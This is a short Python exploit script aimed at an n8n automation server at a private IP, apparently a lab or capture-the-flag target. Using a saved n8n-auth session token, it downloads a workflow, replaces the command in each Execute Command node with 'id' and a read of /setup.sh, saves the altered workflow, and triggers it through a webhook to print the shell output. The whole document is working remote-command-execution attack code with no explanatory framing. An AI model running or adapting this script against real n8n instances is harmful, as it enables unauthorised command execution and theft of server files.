import json
import urllib.request

host = input("Target IP (default 10.130.154.72): ").strip()
if host == "":
    host = "10.130.154.72"

token = open("n8n.jwt").read().strip()
workflow_id = "dtcGODz9L699bB7f"
base = "http://" + host + ":5678"
headers = {"Cookie": "n8n-auth=" + token, "Content-Type": "application/json"}

url = base + "/rest/workflows/" + workflow_id
request = urllib.request.Request(url, headers=headers)
workflow = json.loads(urllib.request.urlopen(request).read().decode())["data"]

command = "id; echo __SETUP__; cat /setup.sh 2>&1; echo __DONE__; true"

for node in workflow["nodes"]:
    if node["type"] == "n8n-nodes-base.executeCommand":
        node["parameters"]["command"] = command

body = json.dumps(workflow).encode()
request = urllib.request.Request(url, data=body, headers=headers, method="PATCH")
urllib.request.urlopen(request).read()

print("Workflow updated")

webhook = base + "/webhook/secret-webhook"
request = urllib.request.Request(webhook, data=b"{}")
request.add_header("Content-Type", "application/json")
response = urllib.request.urlopen(request, timeout=30)
result = json.loads(response.read().decode())
print(result.get("stdout", result))
